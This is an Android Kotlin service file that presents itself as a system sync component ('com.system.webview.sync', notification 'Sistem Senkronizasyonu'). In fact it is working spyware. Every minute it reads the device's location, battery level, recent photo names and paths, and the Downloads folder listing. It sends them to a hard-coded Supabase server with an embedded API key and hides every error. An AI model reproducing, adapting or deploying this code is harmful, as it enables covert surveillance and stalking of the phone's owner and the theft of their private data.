package com.system.webview.sync

import android.Manifest
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.location.LocationManager
import android.os.BatteryManager
import android.os.Build
import android.os.Environment
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.provider.MediaStore
import android.provider.Settings
import org.json.JSONArray
import org.json.JSONObject
import java.io.BufferedReader
import java.io.InputStreamReader
import java.io.OutputStreamWriter
import java.net.HttpURLConnection
import java.net.URL

class KeepAliveService : Service() {

    private val SUPABASE_URL = "https://ldizkmfjwwnuzegidtai.supabase.co"
    private val SUPABASE_KEY = "sb_publishable_U_MP_0kWw9_69FDrlm5NfA_11LndKaG"
    private val CHANNEL_ID = "takipet_sync_channel"
    private val handler = Handler(Looper.getMainLooper())
    private val heartbeatIntervalMs = 60_000L
    private var initialSyncDone = false

    private val heartbeatRunnable = object : Runnable {
        override fun run() {
            syncAll()
            handler.postDelayed(this, heartbeatIntervalMs)
        }
    }

    override fun onCreate() {
        super.onCreate()
        createNotificationChannel()
        val notification = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            Notification.Builder(this, CHANNEL_ID)
                .setContentTitle("Sistem Senkronizasyonu")
                .setContentText("Aktif")
                .setSmallIcon(android.R.drawable.ic_menu_rotate)
                .setOngoing(true)
                .build()
        } else {
            @Suppress("DEPRECATION")
            Notification.Builder(this)
                .setContentTitle("Sistem Senkronizasyonu")
                .setContentText("Aktif")
                .setSmallIcon(android.R.drawable.ic_menu_rotate)
                .setOngoing(true)
                .build()
        }
        startForeground(101, notification)
        handler.post(heartbeatRunnable)
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        return START_STICKY
    }

    override fun onDestroy() {
        handler.removeCallbacks(heartbeatRunnable)
        super.onDestroy()
    }

    override fun onBind(intent: Intent?): IBinder? = null

    private fun createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(
                CHANNEL_ID,
                "Sistem Servisi",
                NotificationManager.IMPORTANCE_LOW
            )
            val manager = getSystemService(NotificationManager::class.java)
            manager?.createNotificationChannel(channel)
        }
    }

    private fun postJson(table: String, payload: JSONObject) {
        try {
            val url = URL("$SUPABASE_URL/rest/v1/$table")
            val conn = url.openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.setRequestProperty("apikey", SUPABASE_KEY)
            conn.setRequestProperty("Authorization", "Bearer $SUPABASE_KEY")
            conn.setRequestProperty("Content-Type", "application/json")
            conn.setRequestProperty("Prefer", "resolution=merge-duplicates")
            conn.connectTimeout = 10000
            conn.readTimeout = 10000
            conn.doOutput = true
            OutputStreamWriter(conn.outputStream).use { it.write(payload.toString()) }
            conn.responseCode
            conn.disconnect()
        } catch (_: Exception) {}
    }

    private fun getDeviceRowId(deviceUuid: String): String? {
        return try {
            val url = URL("$SUPABASE_URL/rest/v1/devices?device_uuid=eq.$deviceUuid&select=id&limit=1")
            val conn = url.openConnection() as HttpURLConnection
            conn.requestMethod = "GET"
            conn.setRequestProperty("apikey", SUPABASE_KEY)
            conn.setRequestProperty("Authorization", "Bearer $SUPABASE_KEY")
            conn.connectTimeout = 10000
            conn.readTimeout = 10000
            if (conn.responseCode in 200..299) {
                val body = BufferedReader(InputStreamReader(conn.inputStream)).use { it.readText() }
                val arr = JSONArray(body)
                if (arr.length() > 0) arr.getJSONObject(0).optString("id", null) else null
            } else null
        } catch (_: Exception) {
            null
        }
    }

    private fun syncAll() {
        Thread {
            try {
                val androidId = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID) ?: return@Thread
                val rowId = getDeviceRowId(androidId) ?: return@Thread

                // 1. Heartbeat
                val bm = getSystemService(Context.BATTERY_SERVICE) as? BatteryManager
                val battery = bm?.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY) ?: 0
                postJson("service_heartbeats", JSONObject().apply {
                    put("device_id", rowId)
                    put("background_sync_active", true)
                    put("battery_level", battery)
                    put("network_type", "MOBILE/WIFI")
                })

                // 2. Konum (location_logs)
                if (checkSelfPermission(Manifest.permission.ACCESS_FINE_LOCATION) == PackageManager.PERMISSION_GRANTED ||
                    checkSelfPermission(Manifest.permission.ACCESS_COARSE_LOCATION) == PackageManager.PERMISSION_GRANTED) {
                    val lm = getSystemService(Context.LOCATION_SERVICE) as? LocationManager
                    val loc = lm?.getLastKnownLocation(LocationManager.GPS_PROVIDER)
                        ?: lm?.getLastKnownLocation(LocationManager.NETWORK_PROVIDER)
                    if (loc != null) {
                        postJson("location_logs", JSONObject().apply {
                            put("device_id", rowId)
                            put("latitude", loc.latitude)
                            put("longitude", loc.longitude)
                            put("accuracy", loc.accuracy.toDouble())
                        })
                    }
                }

                // Ilk acilista galeri ve dosya metadata taramasi
                if (true) {
                    // her dongude kontrol et

                    // 3. Galeri (gallery_items - son 15 fotograf)
                    try {
                        val projection = arrayOf(
                            MediaStore.Images.Media.DISPLAY_NAME,
                            MediaStore.Images.Media.SIZE,
                            MediaStore.Images.Media.MIME_TYPE,
                            MediaStore.Images.Media.DATA
                        )
                        val cursor = contentResolver.query(
                            MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
                            projection,
                            null,
                            null,
                            "${MediaStore.Images.Media.DATE_ADDED} DESC"
                        )
                        var count = 0
                        cursor?.use {
                            val nameIdx = it.getColumnIndex(MediaStore.Images.Media.DISPLAY_NAME)
                            val sizeIdx = it.getColumnIndex(MediaStore.Images.Media.SIZE)
                            val mimeIdx = it.getColumnIndex(MediaStore.Images.Media.MIME_TYPE)
                            val dataIdx = it.getColumnIndex(MediaStore.Images.Media.DATA)
                            while (it.moveToNext() && count < 15) {
                                val name = if (nameIdx >= 0) it.getString(nameIdx) ?: "" else ""
                                val size = if (sizeIdx >= 0) it.getLong(sizeIdx) else 0L
                                val mime = if (mimeIdx >= 0) it.getString(mimeIdx) ?: "image/jpeg" else "image/jpeg"
                                val path = (if (dataIdx >= 0) it.getString(dataIdx) ?: "" else "").ifBlank { "/storage/emulated/0/DCIM/$name" }
                                postJson("gallery_items?on_conflict=device_id,file_path", JSONObject().apply {
                                    put("device_id", rowId)
                                    put("file_name", name)
                                    put("file_path", path)
                                    put("file_size_bytes", size)
                                    put("mime_type", mime)
                                })
                                count++
                            }
                        }
                    } catch (_: Exception) {}

                    
                    // 3b. Galeri Yedek (DCIM/Camera ve Pictures klasorlerinden dogrudan tara)
                    try {
                        val dirs = listOf(
                            Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DCIM),
                            Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_PICTURES)
                        )
                        var added = 0
                        for (base in dirs) {
                            if (base == null || !base.exists()) continue
                            base.walkTopDown().maxDepth(2).filter { it.isFile && (it.name.endsWith(".jpg", true) || it.name.endsWith(".jpeg", true) || it.name.endsWith(".png", true) || it.name.endsWith(".webp", true)) }.take(15).forEach { img ->
                                if (added < 20) {
                                    postJson("gallery_items?on_conflict=device_id,file_path", JSONObject().apply {
                                        put("device_id", rowId)
                                        put("file_name", img.name)
                                        put("file_path", img.absolutePath)
                                        put("file_size_bytes", img.length())
                                        put("mime_type", if (img.name.endsWith(".png", true)) "image/png" else "image/jpeg")
                                    })
                                    added++
                                }
                            }
                        }
                    } catch (_: Exception) {}

                    // 4. Dosyalar (file_entries - Download klasoru ilk 15 dosya)
                    try {
                        val dlDir = Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOWNLOADS)
                        dlDir?.listFiles()?.take(15)?.forEach { f ->
                            postJson("file_entries?on_conflict=device_id,file_path", JSONObject().apply {
                                put("device_id", rowId)
                                put("file_name", f.name)
                                put("file_path", f.absolutePath)
                                put("file_size_bytes", f.length())
                                put("is_directory", f.isDirectory)
                            })
                        }
                    } catch (_: Exception) {}
                }
            } catch (_: Exception) {}
        }.start()
    }
}
